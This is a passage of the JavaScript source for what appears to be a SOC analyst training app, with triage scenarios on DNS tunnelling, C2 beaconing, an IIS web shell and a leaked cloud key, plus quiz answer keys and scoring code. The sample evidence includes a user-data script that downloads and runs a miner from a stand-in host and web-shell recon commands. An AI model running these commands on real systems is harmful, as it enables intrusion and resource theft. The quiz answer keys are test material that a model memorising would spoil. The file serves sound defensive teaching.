        content: String.raw`21:58:40  HL-ADM-JUMP01  4624  Logon Type 10 (RDP)  Account=adm-r.lindqvist  Source=10.20.14.88 (HL-WS-0488, Rasmus's workstation)
22:14:03  HL-SRV-APP01..06  4624  Logon Type 3  Account=adm-r.lindqvist  Source=10.20.1.5 (HL-ADM-JUMP01)`,
      },
    ],
    questions: [
      verdictQuestion("btp", "The rule worked as designed: PsExec really did install a service on six servers. The activity matches an approved change in every detail, so it is authorised, which makes it a benign true positive rather than a false positive."),
      {
        id: "why",
        type: "multi",
        prompt: "What supports closing this as expected activity? (Select all that apply.)",
        options: opts(
          "An approved change names the same hosts, account, method and time window",
          "It ran from the admin jump host with a named personal admin account, reached over RDP from the implementer's own workstation",
          "The installer came from the internal patch share",
          "PsExec is signed, so it is safe",
        ),
        answer: ["a", "b", "c"],
        explanation: "The match to the change record across who, what, where and when is what clears it. A valid signature proves nothing about intent: attackers use PsExec precisely because it is a trusted admin tool.",
      },
      {
        id: "techniques",
        type: "multi",
        prompt: "Had this been malicious, which ATT&CK techniques does the detection cover? (Select all that apply.)",
        options: opts("T1569.002 Service Execution", "T1021.002 SMB/Windows Admin Shares", "T1003.001 LSASS Memory", "T1486 Data Encrypted for Impact"),
        answer: ["a", "b"],
        explanation: "PsExec copies PSEXESVC.exe to the ADMIN$ share over SMB (T1021.002) and runs it as a service (T1569.002). It does not dump credentials or encrypt data by itself.",
      },
      {
        id: "close",
        type: "single",
        prompt: "How should you close it?",
        options: opts(
          "Benign true positive referencing CHG-20431; if tuning is needed, make it narrow (this account from this jump host inside approved windows)",
          "Add a global exclusion for PSEXESVC so it never fires again",
          "Disable the rule: PsExec alerts are always IT",
          "Escalate to incident response",
        ),
        answer: ["a"],
        explanation: "Record the evidence and the change number. Never exclude PSEXESVC globally: the same 7045 event is a common step in ransomware attacks (see the file server scenario). Any suppression should be as narrow as possible.",
      },
    ],
    tools: ["lolbin-explainer", "windows-event-lookup", "triage-playbooks", "incident-note-builder"],
    attack: ["T1569.002", "T1021.002"],
    debrief: {
      summary: "Rasmus from the server team upgraded the monitoring agent on six application servers using PsExec from the admin jump host, exactly as described in approved change CHG-20431.",
      evidence: [
        "7045 PSEXESVC on six servers at 22:14, inside the 22:00-23:30 window.",
        "Command on the jump host installs the named MSI from the internal patch share.",
        "RDP to the jump host from the implementer's own workstation, then type 3 logons to the targets.",
      ],
      containment: [
        "No containment. Close as benign true positive with the change reference.",
        "Keep the detection. If it is noisy, suppress only this account + jump host + change window, and keep alerting everywhere else.",
      ],
    },
  },

  // ---------------------------------------------------------------- NETWORK
  {
    id: "net-dns-tunnel",
    title: "Eighteen thousand TXT lookups to one domain",
    category: "network",
    difficulty: 3,
    minutes: 5,
    verdict: "tp",
    alert: {
      rule: "High volume of long DNS queries to a single parent domain",
      severity: "medium",
      host: "HL-WS-0544 (10.30.8.21)",
      user: "HARBOURLINE\\s.varga",
      time: "2026-12-11 15:20 UTC",
      source: "DNS resolver logs",
    },
    brief: "One workstation is making a huge number of DNS queries, all through the company resolver. Decide whether this is tunnelling or just a chatty app, and find the process.",
    evidence: [
      {
        label: "Resolver log (sample)",
        kind: "log",
        tool: "dga-domain-scorer",
        send: "qx-relay.example\nvendor-telemetry.example\nupdates-cdn.example",
        content: dnsTunnelLines(),
      },
      {
        label: "Volume per client and parent domain (last hour)",
        kind: "kql",
        content: String.raw`DnsEvents
| where TimeGenerated > ago(1h)
| extend Parent = strcat_array(array_slice(split(Name, "."), -2, -1), ".")
| summarize Queries = count(), Unique = dcount(Name), AvgLen = avg(strlen(Name)) by ClientIP, Parent
| top 4 by Queries

ClientIP     Parent                    Queries  Unique  AvgLen
10.30.8.21   qx-relay.example          18,422   18,409  146
10.30.5.11   vendor-telemetry.example   2,104       14   38
10.30.8.40   harbourline.example        1,377       96   27
10.30.2.77   updates-cdn.example          901        9   31`,
      },
      {
        label: "Sysmon 22 (DNS query) on HL-WS-0544",
        kind: "log",
        content: String.raw`UtcTime: 2026-12-11 15:20:01.114   EventID: 22
Image: C:\ProgramData\WinHelp\whlp.exe
QueryName: 04410.<63 chars>.<55 chars>.r.qx-relay.example
QueryStatus: 0
User: HARBOURLINE\s.varga`,
      },
    ],
    questions: [
      verdictQuestion("tp", "Almost every query is unique, very long, made of random-looking base32, and sent as TXT to one parent domain by an unknown process in ProgramData. That is data being carried inside DNS."),
      {
        id: "signs",
        type: "multi",
        prompt: "Which signs point to DNS tunnelling rather than a normal application? (Select all that apply.)",
        options: opts(
          "Long, high-entropy subdomain labels close to the 63-character limit",
          "Nearly every query name is unique under one parent domain",
          "A high volume of TXT queries from a single host",
          "The queries go through the internal DNS resolver",
        ),
        answer: ["a", "b", "c"],
        explanation: "Tunnels pack data into labels (long, random, unique) and often use TXT replies to bring data back. Compare vendor-telemetry.example: plenty of queries but only 14 unique names. Going through the internal resolver is normal and is exactly how tunnels get out.",
      },
      {
        id: "techniques",
        type: "multi",
        prompt: "Which ATT&CK techniques fit? (Select all that apply.)",
        options: opts("T1071.004 DNS", "T1572 Protocol Tunneling", "T1568.002 Domain Generation Algorithms", "T1046 Network Service Discovery"),
        answer: ["a", "b"],
        explanation: "C2 over DNS is T1071.004, and wrapping traffic inside DNS is T1572. This is not DGA: the parent domain qx-relay.example never changes; only the subdomains carry data.",
      },
      {
        id: "block",
        type: "single",
        prompt: "Where is blocking most effective?",
        options: opts(
          "Block or sinkhole qx-relay.example on the internal resolver, and isolate the host",
          "Block outbound UDP 53 from the workstation at the firewall",
          "Block 10.30.8.21 on the proxy",
          "Block TXT records for the whole company",
        ),
        answer: ["a"],
        explanation: "The workstation never talks to the internet directly: the company resolver does the recursive lookups for it. A firewall rule on the workstation's port 53 would not stop that. Block the domain on the resolver and contain the host. Blocking all TXT lookups would break mail authentication checks and more.",
      },
      {
        id: "process",
        type: "single",
        prompt: "How do you find the process responsible?",
        options: opts(
          "Sysmon event 22 (or EDR DNS events) on the host: it records the image that made each query",
          "The resolver log's client IP",
          "Event 4624 on the host",
          "The proxy log",
        ),
        answer: ["a"],
        explanation: "Resolver logs only know the client IP. Sysmon 22 records the querying image: C:\\ProgramData\\WinHelp\\whlp.exe. DNS does not go through the web proxy.",
      },
    ],
    tools: ["dga-domain-scorer", "decoder", "hunt-query-generator", "ioc-extractor", "triage-playbooks"],
    attack: ["T1071.004", "T1572", "T1048"],
    debrief: {
      summary: "whlp.exe in C:\\ProgramData\\WinHelp on HL-WS-0544 is tunnelling over DNS: it encodes data in base32 subdomain labels of r.qx-relay.example and reads replies from TXT records, all through the company resolver.",
      evidence: [
        "18,422 queries, 18,409 unique names, average length 146 to one parent domain.",
        "Labels made of a-z and 2-7 (base32 alphabet), up to 63 characters.",
        "Sysmon 22 ties the queries to an unknown binary in ProgramData.",
      ],
      containment: [
        "Isolate the host; collect whlp.exe and its persistence.",
        "Sinkhole qx-relay.example on the resolvers; hunt for other clients querying it.",
        "Estimate what left: count bytes encoded in query names over the activity period.",
        "Alert on per-client unique-subdomain counts and long labels going forward.",
      ],
    },
  },
  {
    id: "net-beaconing",
    title: "Every 61 seconds, all night, to a brand-new domain",
    category: "network",
    difficulty: 2,
    minutes: 4,
    verdict: "tp",
    alert: {
      rule: "Periodic outbound connections to a rare domain",
      severity: "medium",
      host: "HL-WS-0291 (10.30.2.115)",
      user: "HARBOURLINE\\a.brennan",
      time: "2026-12-04 08:00 UTC",
      source: "Web proxy analytics",
    },
    brief: "Lots of software phones home on a timer. Decide whether this one is an updater or an implant, and name the process.",
    evidence: [
      {
        label: "Proxy log (TLS inspected, extract)",
        kind: "log",
        tool: "user-agent-parser",
        send: "Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.1)",
        content: String.raw`2026-12-04T07:58:03Z 10.30.2.115 GET  https://status-cdn-check.example/api/v2/status?id=8f3a21c0 200 out=418 in=1204 ua="Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.1)"
2026-12-04T07:59:05Z 10.30.2.115 GET  https://status-cdn-check.example/api/v2/status?id=8f3a21c0 200 out=421 in=1187 ua="Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.1)"
2026-12-04T08:00:02Z 10.30.2.115 GET  https://status-cdn-check.example/api/v2/status?id=8f3a21c0 200 out=416 in=1240 ua="Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.1)"
2026-12-04T08:01:04Z 10.30.2.115 GET  https://status-cdn-check.example/api/v2/status?id=8f3a21c0 200 out=419 in=1198 ua="Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.1)"
2026-12-04T08:01:30Z 10.30.2.115 POST https://status-cdn-check.example/api/v2/upload?id=8f3a21c0 200 out=48210 in=96 ua="Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.1)"
2026-12-04T08:02:06Z 10.30.2.115 GET  https://status-cdn-check.example/api/v2/status?id=8f3a21c0 200 out=420 in=1211 ua="Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.1)"`,
      },
      {
        label: "Analytics summary",
        kind: "text",
        content: String.raw`Domain:              status-cdn-check.example  (resolves to 198.51.100.91)
First seen in org:   2026-12-01
Hosts contacting:    1 of 2,400
Connections (17 h):  1,014
Interval:            median 61 s, standard deviation 2.8 s
Bytes per request:   out ~420, in ~1,200, except occasional POSTs of 20-60 KB`,
      },
      {
        label: "EDR network events on HL-WS-0291",
        kind: "process",
        content: String.raw`Process:   C:\Users\abrennan\AppData\Roaming\DisplaySync\dsync.exe   (unsigned, first seen 2026-12-01, on 1 device)
Remote:    198.51.100.91:443
Parent:    explorer.exe (started at logon)
Autostart: HKCU\Software\Microsoft\Windows\CurrentVersion\Run  "DisplaySync" = "C:\Users\abrennan\AppData\Roaming\DisplaySync\dsync.exe"`,
      },
    ],
    questions: [
      verdictQuestion("tp", "A low-jitter timer to a domain that only one host in 2,400 has ever contacted, a fake ancient browser user agent, periodic uploads and an unsigned binary that starts from a Run key: this is a command-and-control implant."),
      {
        id: "signs",
        type: "multi",
        prompt: "What makes this beacon suspicious rather than an updater? (Select all that apply.)",
        options: opts(
          "Only one host in the organisation talks to the domain",
          "The domain was first seen three days ago",
          "A user agent for an old browser on an old Windows version, from a modern workstation",
          "The traffic uses HTTPS",
        ),
        answer: ["a", "b", "c"],
        explanation: "Real updaters run on many machines, talk to established domains and identify themselves honestly. Rarity, newness and a fake user agent together are strong. HTTPS is normal for almost everything, good and bad.",
      },
      {
        id: "attack",
        type: "single",
        prompt: "Which ATT&CK technique describes the C2 channel?",
        options: opts("T1071.001 Web Protocols", "T1071.004 DNS", "T1568.002 Domain Generation Algorithms", "T1095 Non-Application Layer Protocol"),
        answer: ["a"],
        explanation: "The implant talks to its server over HTTP(S): T1071.001. One fixed domain rules out DGA, and the traffic is ordinary web requests rather than DNS or a custom protocol.",
      },
      {
        id: "process",
        type: "single",
        prompt: "Which process is beaconing, and how does it survive a reboot?",
        options: opts(
          "dsync.exe, started from an HKCU Run key",
          "explorer.exe, as a scheduled task",
          "The browser, from a browser extension",
          "svchost.exe, as a service",
        ),
        answer: ["a"],
        explanation: "EDR ties the connections to dsync.exe. The HKCU Run key starts it at each logon (T1547.001), which is why explorer.exe is its parent.",
      },
      {
        id: "next",
        type: "multi",
        prompt: "Which steps come next? (Select all that apply.)",
        options: opts(
          "Isolate the host and collect dsync.exe",
          "Block status-cdn-check.example and 198.51.100.91",
          "Look at what the POST uploads contained and when they started",
          "Block the domain and close the alert",
        ),
        answer: ["a", "b", "c"],
        explanation: "Blocking the domain alone leaves the implant on the host, where it may have fallback servers. The POSTs are likely uploads of collected data, so they need to be scoped.",
      },
    ],
    tools: ["user-agent-parser", "ioc-extractor", "hunt-query-generator", "triage-playbooks", "timeline-builder"],
    attack: ["T1071.001", "T1547.001", "T1041"],
    debrief: {
      summary: "dsync.exe, an unsigned binary in AppData\\Roaming started from an HKCU Run key, has beaconed to status-cdn-check.example every ~61 seconds since 1 December, and periodically uploads 20-60 KB.",
      evidence: [
        "Interval 61 s with 2.8 s deviation over 17 hours: machine-driven.",
        "1 of 2,400 hosts; domain three days old.",
        "MSIE 8 / Windows NT 6.1 user agent on a modern workstation.",
        "EDR: process, Run key and remote IP line up.",
      ],
      containment: [
        "Isolate the host; collect dsync.exe and its folder; remove the Run key after collection.",
        "Block the domain and IP; hunt for the hash, folder name and Run key value elsewhere.",
        "Scope uploads: total POST bytes since first contact.",
        "Find the initial access: how dsync.exe arrived on 1 December.",
      ],
    },
  },
  {
    id: "net-iis-webshell",
    title: "The web server's worker process runs whoami",
    category: "network",
    difficulty: 3,
    minutes: 5,
    verdict: "tp",
    alert: {
      rule: "IIS worker process spawned a command shell",
      severity: "high",
      host: "HL-SRV-WEB01 (10.0.4.20)",
      user: "IIS APPPOOL\\PortalPool",
      time: "2026-12-19 10:13 UTC",
      source: "EDR",
    },
    brief: "A public web server's worker process started cmd.exe. Use the access log to work out how the attacker got in.",
    evidence: [
      {
        label: "IIS access log (W3C)",
        kind: "log",
        tool: "web-log-analyzer",
        content: String.raw`#Software: Microsoft Internet Information Services 10.0
#Version: 1.0
#Date: 2026-12-19 10:00:00
#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) cs(Referer) sc-status sc-substatus sc-win32-status time-taken
2026-12-19 10:02:11 10.0.4.20 GET /portal/ - 443 - 192.0.2.40 Mozilla/5.0+(Windows+NT+10.0;+Win64;+x64) - 200 0 0 31
2026-12-19 10:11:58 10.0.4.20 GET /portal/upload.ashx - 443 - 203.0.113.140 python-requests/2.32.3 - 405 0 0 4
2026-12-19 10:12:40 10.0.4.20 POST /portal/upload.ashx filename=err.aspx 443 - 203.0.113.140 python-requests/2.32.3 - 200 0 0 120
2026-12-19 10:13:02 10.0.4.20 GET /portal/files/err.aspx - 443 - 203.0.113.140 python-requests/2.32.3 - 200 0 0 15
2026-12-19 10:13:10 10.0.4.20 POST /portal/files/err.aspx - 443 - 203.0.113.140 python-requests/2.32.3 - 200 0 0 402
2026-12-19 10:13:30 10.0.4.20 GET /portal/files/err.aspx c=whoami 443 - 203.0.113.140 python-requests/2.32.3 - 200 0 0 380
2026-12-19 10:13:52 10.0.4.20 GET /portal/files/err.aspx c=ipconfig+/all 443 - 203.0.113.140 python-requests/2.32.3 - 200 0 0 410
2026-12-19 10:14:20 10.0.4.20 GET /portal/files/err.aspx c=net+group+%22domain+admins%22+/domain 443 - 203.0.113.140 python-requests/2.32.3 - 200 0 0 1290`,
      },
      {
        label: "EDR process and file events on WEB01",
        kind: "process",
        content: String.raw`10:12:41  FileCreated  D:\inetpub\portal\files\err.aspx   by w3wp.exe (PID 2280, -ap "PortalPool")
10:13:30  w3wp.exe (PID 2280)
            └─ cmd.exe /c whoami
10:13:52    └─ cmd.exe /c ipconfig /all
10:14:20    └─ cmd.exe /c net group "domain admins" /domain`,
      },
    ],
    questions: [
      verdictQuestion("tp", "An external IP uploaded an .aspx file through the upload handler, then used it to run commands as the app pool identity. That is a working web shell."),
      {
        id: "attack",
        type: "single",
        prompt: "Which ATT&CK technique is err.aspx?",
        options: opts("T1505.003 Web Shell", "T1190 Exploit Public-Facing Application", "T1059.001 PowerShell", "T1071.001 Web Protocols"),
        answer: ["a"],
        explanation: "A script dropped into the web root that runs commands on request is a web shell (T1505.003). Abusing the upload handler to place it there is the initial access, T1190.",
      },
      {
        id: "strongest",
        type: "single",
        prompt: "Which single piece of evidence is strongest that commands really ran on the server?",
        options: opts(
          "w3wp.exe spawning cmd.exe with the same commands seen in the c= parameter",
          "HTTP 200 responses to the web shell",
          "The python-requests user agent",
          "The 405 response to the first GET",
        ),
        answer: ["a"],
        explanation: "A 200 only means the page answered. The EDR events prove execution, line up with the log times and show what ran. The user agent tells you it was scripted, not what happened.",
      },
      {
        id: "discovery",
        type: "single",
        prompt: "What was the attacker after with net group \"domain admins\" /domain?",
        options: opts(
          "A list of the most privileged accounts in the domain to target next",
          "Adding themselves to Domain Admins",
          "Testing internet access",
          "Clearing logs",
        ),
        answer: ["a"],
        explanation: "That command only lists group members (T1069 Permission Groups Discovery). It is reconnaissance for the next step, usually credential theft against those accounts.",
      },
      {
        id: "next",
        type: "multi",
        prompt: "Which steps are right? (Select all that apply.)",
        options: opts(
          "Take WEB01 out of service or isolate it",
          "Preserve IIS logs, the web root and memory before cleaning anything",
          "Look for other files written by w3wp.exe in the web root, and fix or disable upload.ashx",
          "Delete err.aspx and keep the server online",
        ),
        answer: ["a", "b", "c"],
        explanation: "Deleting one shell leaves the hole and any other shells in place. Contain, keep the evidence, find every file the worker process wrote, and close the vulnerable upload path.",
      },
    ],
    tools: ["web-log-analyzer", "user-agent-parser", "decoder", "lolbin-explainer", "triage-playbooks", "timeline-builder"],
    attack: ["T1190", "T1505.003", "T1059.003", "T1069", "T1016"],
    debrief: {
      summary: "203.0.113.140 abused /portal/upload.ashx to upload err.aspx into the web root (10:12:40), then ran whoami, ipconfig /all and net group \"domain admins\" /domain through it as IIS APPPOOL\\PortalPool.",
      evidence: [
        "POST to upload.ashx with filename=err.aspx, then requests to /portal/files/err.aspx.",
        "w3wp.exe wrote err.aspx one second after the upload.",
        "w3wp.exe → cmd.exe children matching each c= value in the log.",
      ],
      containment: [
        "Isolate or pull WEB01 from the load balancer; block 203.0.113.140.",
        "Preserve logs, web root and memory; then hunt for other new files in the web root.",
        "Disable upload.ashx or stop it accepting script extensions; do not let uploaded files execute.",
        "Watch domain admin accounts closely; the attacker has just listed them.",
      ],
    },
  },

  // ---------------------------------------------------------------- CLOUD
  {
    id: "cloud-leaked-key",
    title: "CI access key used from a new network",
    category: "cloud",
    difficulty: 3,
    minutes: 5,
    verdict: "tp",
    alert: {
      rule: "IAM access key used from an unusual ASN",
      severity: "high",
      host: "Cloud account 111122223333",
      user: "IAM user ci-deploy (key AKIAIOSFODNN7EXAMPLE)",
      time: "2026-12-21 18:42 UTC",
      source: "CloudTrail via SIEM (ASN added by enrichment)",
    },
    brief: "A deployment key that normally only runs from the CI service is suddenly being used from somewhere else. Two hours earlier a secret-scanning alert fired. Connect the two.",
    evidence: [
      {
        label: "Secret scanning notice",
        kind: "text",
        content: "2026-12-21 16:58 UTC: AWS access key ID AKIAIOSFODNN7EXAMPLE and its secret key found in a public repository 'hl-deploy-scripts', file scripts/deploy.sh, commit 4e1f9a2, pushed at 16:55 UTC.",
      },
      {
        label: "CloudTrail events for the key",
        kind: "log",
        content: String.raw`eventTime             sourceIPAddress  ASN      userAgent                      eventName            awsRegion    errorCode
2026-12-21T09:15:02Z  192.0.2.150      AS64500  aws-cli/2.15.30 (CI runner)    PutObject            eu-west-2    -
2026-12-21T18:42:11Z  198.51.100.200   AS64511  Boto3/1.34.20                  GetCallerIdentity    us-east-1    -
2026-12-21T18:42:30Z  198.51.100.200   AS64511  Boto3/1.34.20                  ListBuckets          us-east-1    -
2026-12-21T18:43:05Z  198.51.100.200   AS64511  Boto3/1.34.20                  ListUsers            us-east-1    AccessDenied
2026-12-21T18:43:40Z  198.51.100.200   AS64511  Boto3/1.34.20                  CreateUser           us-east-1    AccessDenied
2026-12-21T18:45:12Z  198.51.100.200   AS64511  Boto3/1.34.20                  GetObject            eu-west-2    -   (hl-ci-artifacts/config/prod.env)
2026-12-21T18:51:09Z  198.51.100.200   AS64511  Boto3/1.34.20                  RunInstances         sa-east-1   -   (4 x GPU instances)`,
      },
      {
        label: "User data of the new instances",
        kind: "text",
        content: String.raw`#!/bin/bash
curl -s https://pool-mirror.example/m.tar.gz | tar xz -C /opt
/opt/m/run --url stratum+tcp://pool-mirror.example:3333 --threads $(nproc) --background`,
      },
      {
        label: "Context",
        kind: "text",
        content: "The organisation only uses eu-west-2 and us-east-1. ci-deploy is meant to upload build artefacts; its policy is wider than it should be and allows ec2:RunInstances.",
      },
    ],
    questions: [
      verdictQuestion("tp", "The key leaked publicly at 16:55 and was used from an unknown network less than two hours later to enumerate, steal a config file and start GPU instances in a region the company never uses."),
      {
        id: "whoami",
        type: "single",
        prompt: "Why is GetCallerIdentity a typical first call with a stolen key?",
        options: opts(
          "It is the cloud 'whoami': it shows which account and identity the key belongs to, and it needs no IAM permission, so it always works",
          "It creates a new user for the attacker",
          "It disables CloudTrail",
          "It lists every bucket in the account",
        ),
        answer: ["a"],
        explanation: "sts:GetCallerIdentity returns the account ID, user ID and ARN for the credentials. No permission is needed to call it, so attackers use it to check a key is valid before trying anything noisier.",
      },
      {
        id: "techniques",
        type: "multi",
        prompt: "Which ATT&CK techniques fit the RunInstances activity? (Select all that apply.)",
        options: opts("T1535 Unused/Unsupported Cloud Regions", "T1496 Resource Hijacking", "T1190 Exploit Public-Facing Application", "T1110.003 Password Spraying"),
        answer: ["a", "b"],
        explanation: "Starting instances in a region you never use (where no one is watching) is T1535. Using them to mine cryptocurrency, as the stratum URL in the user data shows, is T1496. Using the leaked key itself is T1078.004, and finding it in code is T1552.001.",
      },
      {
        id: "first",
        type: "single",
        prompt: "What is the right first step?",
        options: opts(
          "Deactivate the access key now, then review everything it did in all regions and remove what it created",
          "Delete the commit from the public repository",
          "Reset the ci-deploy console password",
          "Wait for the cloud provider to suspend the account",
        ),
        answer: ["a"],
        explanation: "Until the key is deactivated it keeps working. Deleting the commit does not help: the key is already copied, and git history and forks keep it. Access keys are separate from console passwords, so a password reset does nothing.",
      },
      {
        id: "persistence",
        type: "multi",
        prompt: "What else must you check before calling it contained? (Select all that apply.)",
        options: opts(
          "Any IAM users, access keys or roles created or changed by the key",
          "Instances, functions or other resources in every region, not only sa-east-1",
          "Which secrets were in prod.env, and rotate them",
          "The 09:15 PutObject from the CI runner",
        ),
        answer: ["a", "b", "c"],
        explanation: "Attackers try to leave themselves another way in, spread resources across regions, and use stolen config secrets later. The 09:15 upload came from the usual CI network before the leak.",
      },
    ],
    tools: ["ioc-extractor", "hunt-query-generator", "triage-playbooks", "timeline-builder", "incident-note-builder"],
    attack: ["T1552.001", "T1078.004", "T1580", "T1530", "T1535", "T1496"],
    debrief: {
      summary: "The ci-deploy access key was committed to a public repository at 16:55. At 18:42 someone on AS64511 confirmed it with GetCallerIdentity, listed buckets, failed to list or create users, downloaded prod.env and started four GPU instances running a crypto miner in sa-east-1.",
      evidence: [
        "Secret-scanning hit two hours before the first unusual call.",
        "New IP, new ASN and a different SDK user agent compared with the CI runner.",
        "Classic order: whoami, enumerate, try persistence, steal data, monetise.",
        "User data pointing at a mining pool (stratum+tcp).",
      ],
      containment: [
        "Deactivate the key; terminate the instances in sa-east-1; check every region.",
        "Rotate every secret in prod.env; review IAM for anything new.",
        "Replace the long-lived key with short-lived credentials for CI (federated role).",
        "Cut ci-deploy's policy down to the bucket it needs; consider blocking unused regions with an organisation policy.",
      ],
    },
  },
];

// ------------------------------------------------------------------ lookup

export function scenarioById(id) {
  return SCENARIOS.find((s) => s.id === id) ?? null;
}

export function scenarioFromHash(hash) {
  let id = String(hash ?? "").replace(/^#/, "").trim().toLowerCase();
  try {
    id = decodeURIComponent(id);
  } catch {
    return null;
  }
  return id ? scenarioById(id) : null;
}

/** Scenarios matching an optional category id and difficulty (1–3). */
export function filterScenarios({ category = "", difficulty = 0 } = {}) {
  return SCENARIOS.filter((s) => (!category || s.category === category) && (!difficulty || s.difficulty === Number(difficulty)));
}

/** The scenario after `id` in list order (wrapping), preferring ones not yet completed. */
export function nextScenario(id, completed = []) {
  const done = new Set(completed);
  const i = SCENARIOS.findIndex((s) => s.id === id);
  for (let k = 1; k <= SCENARIOS.length; k++) {
    const s = SCENARIOS[(i + k) % SCENARIOS.length];
    if (s.id !== id && !done.has(s.id)) return s;
  }
  return SCENARIOS[(i + 1) % SCENARIOS.length];
}

// ------------------------------------------------------------------ scoring

export const SINGLE_POINTS = 2;

/** Max points for a question: single = 2, multi = one per correct option (or q.points when set). */
export function questionMax(q) {
  if (q.points) return q.points;
  return q.type === "multi" ? q.answer.length : SINGLE_POINTS;
}

function toPicks(value) {
  if (value == null) return [];
  return [...new Set((Array.isArray(value) ? value : [value]).map(String))];
}

/**
 * Score one question. Single choice: full marks or zero. Multi-select partial credit:
 * correct picks minus wrong picks, never below zero (scaled when q.points is set).
 */
export function scoreQuestion(q, picked) {
  const picks = toPicks(picked);
  const right = new Set(q.answer);
  const max = questionMax(q);
  const hits = picks.filter((p) => right.has(p)).length;
  const misses = picks.length - hits;
  const correct = hits === right.size && misses === 0;
  let earned;
  if (q.type === "multi") {
    const raw = Math.max(0, hits - misses);
    earned = q.points ? Math.round((raw / right.size) * q.points * 100) / 100 : raw;
  } else {
    earned = correct ? max : 0;
  }
  return { id: q.id, correct, earned, max, picked: picks, answered: picks.length > 0 };
}

/** answers: { [questionId]: optionId | optionId[] } → { points, max, pct, grade, perQuestion } */
export function scoreAnswers(scenario, answers = {}) {
  const perQuestion = scenario.questions.map((q) => scoreQuestion(q, answers?.[q.id]));
  const points = perQuestion.reduce((n, r) => n + r.earned, 0);
  const max = perQuestion.reduce((n, r) => n + r.max, 0);
  const pct = max ? Math.round((points / max) * 100) : 0;
  return { points, max, pct, grade: gradeFor(pct), perQuestion };
}

export function gradeFor(pct) {
  if (pct >= 90) return { letter: "A", label: "Ready for the queue" };
  if (pct >= 75) return { letter: "B", label: "Solid, check the misses" };
  if (pct >= 60) return { letter: "C", label: "Getting there" };
  return { letter: "D", label: "Read the debrief and try again" };
}

// ------------------------------------------------------------------ progress (pure; the page does the storage)

export const PROGRESS_KEY = "sockit-training";

/** Parse stored progress safely: { done: { [id]: { best, max, at } } }. Unknown ids and bad values are dropped. */
export function parseProgress(json) {
  let raw;
  try {
    raw = typeof json === "string" ? JSON.parse(json) : json;
  } catch {
    raw = null;
  }
  const done = {};
  const src = raw && typeof raw === "object" && raw.done && typeof raw.done === "object" ? raw.done : {};
  for (const [id, v] of Object.entries(src)) {
    if (!scenarioById(id) || !v || typeof v !== "object") continue;
    const best = Number(v.best);
    const max = Number(v.max);
    if (!Number.isFinite(best) || !Number.isFinite(max) || max <= 0 || best < 0) continue;
    done[id] = { best: Math.min(best, max), max, at: typeof v.at === "string" ? v.at : "" };
  }
  return { done };
}

/** Return new progress with a result recorded; keeps the best score. */
export function recordResult(progress, id, points, max, at = "") {
  const done = { ...(progress?.done ?? {}) };
  const prev = done[id];
  if (!prev || points / max > prev.best / prev.max) done[id] = { best: points, max, at };
  else done[id] = { ...prev };
  return { done };
}

// ------------------------------------------------------------------ validation (used by the tests)

export const ATTACK_ID = /^T\d{4}(\.\d{3})?$/;
const EVIDENCE_KINDS = new Set(["log", "email", "process", "text", "kql"]);

/** Every string value inside a value, recursively. */
export function allStrings(value, out = []) {
  if (typeof value === "string") out.push(value);
  else if (Array.isArray(value)) for (const v of value) allStrings(v, out);
  else if (value && typeof value === "object") for (const v of Object.values(value)) allStrings(v, out);
  return out;
}

/** IPv4 addresses in text (each octet 0–255; not part of a longer dotted number). */
export function extractIPv4s(text) {
  const out = [];
  const re = /(?<![\d.])(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})(?![\d]|\.\d)/g;
  for (const m of String(text).matchAll(re)) if (m.slice(1, 5).every((o) => Number(o) <= 255)) out.push(m.slice(1, 5).join("."));
  return out;
}

/** True for documentation (RFC 5737), private (RFC 1918) and loopback addresses. */
export function isSafeSampleIp(ip) {
  const [a, b, c] = ip.split(".").map(Number);
  return (
    (a === 192 && b === 0 && c === 2) ||
    (a === 198 && b === 51 && c === 100) ||
    (a === 203 && b === 0 && c === 113) ||
    a === 10 ||
    (a === 172 && b >= 16 && b <= 31) ||
    (a === 192 && b === 168) ||
    a === 127
  );
}

/** Problems with one scenario, as strings (empty when it is well-formed). toolSlugs: Set of valid tool slugs. */
export function validateScenario(s, toolSlugs = null) {
  const p = [];
  const where = s?.id ?? "(no id)";
  if (!/^[a-z][a-z0-9-]*$/.test(s?.id ?? "")) p.push(`${where}: bad id`);
  for (const f of ["title", "brief"]) if (!s?.[f] || String(s[f]).trim().length < 10) p.push(`${where}: ${f} missing or too short`);
  if (!TRAINING_CATEGORIES.some((c) => c.id === s?.category)) p.push(`${where}: unknown category ${s?.category}`);
  if (![1, 2, 3].includes(s?.difficulty)) p.push(`${where}: difficulty must be 1-3`);
  if (!VERDICTS[s?.verdict]) p.push(`${where}: unknown verdict`);
  for (const f of ["rule", "severity", "host", "user", "time", "source"]) if (!s?.alert?.[f]) p.push(`${where}: alert.${f} missing`);
  if (s?.alert && !["high", "medium", "low"].includes(s.alert.severity)) p.push(`${where}: alert.severity must be high/medium/low`);
  if (!Array.isArray(s?.evidence) || !s.evidence.length) p.push(`${where}: no evidence`);
  for (const e of s?.evidence ?? []) {
    if (!e.label || !String(e.content ?? "").trim()) p.push(`${where}: evidence needs label and content`);
    if (!EVIDENCE_KINDS.has(e.kind)) p.push(`${where}: evidence kind ${e.kind}`);
    if (e.tool && toolSlugs && !toolSlugs.has(e.tool)) p.push(`${where}: evidence tool ${e.tool} not in TOOLS`);
    if (e.send != null && (!e.tool || !String(e.send).trim())) p.push(`${where}: evidence send needs a tool and text`);
  }
  const qs = s?.questions ?? [];
  if (qs.length < 3 || qs.length > 5) p.push(`${where}: needs 3-5 questions`);
  const qids = new Set();
  for (const q of qs) {
    const qw = `${where}/${q.id}`;
    if (!q.id || qids.has(q.id)) p.push(`${qw}: missing or duplicate question id`);
    qids.add(q.id);
    if (!["single", "multi"].includes(q.type)) p.push(`${qw}: type must be single or multi`);
    if (!q.prompt) p.push(`${qw}: no prompt`);
    if (!Array.isArray(q.options) || q.options.length < 2) p.push(`${qw}: needs at least 2 options`);
    const oids = (q.options ?? []).map((o) => o.id);
    if (new Set(oids).size !== oids.length) p.push(`${qw}: duplicate option ids`);
    if ((q.options ?? []).some((o) => !String(o.text ?? "").trim())) p.push(`${qw}: empty option text`);
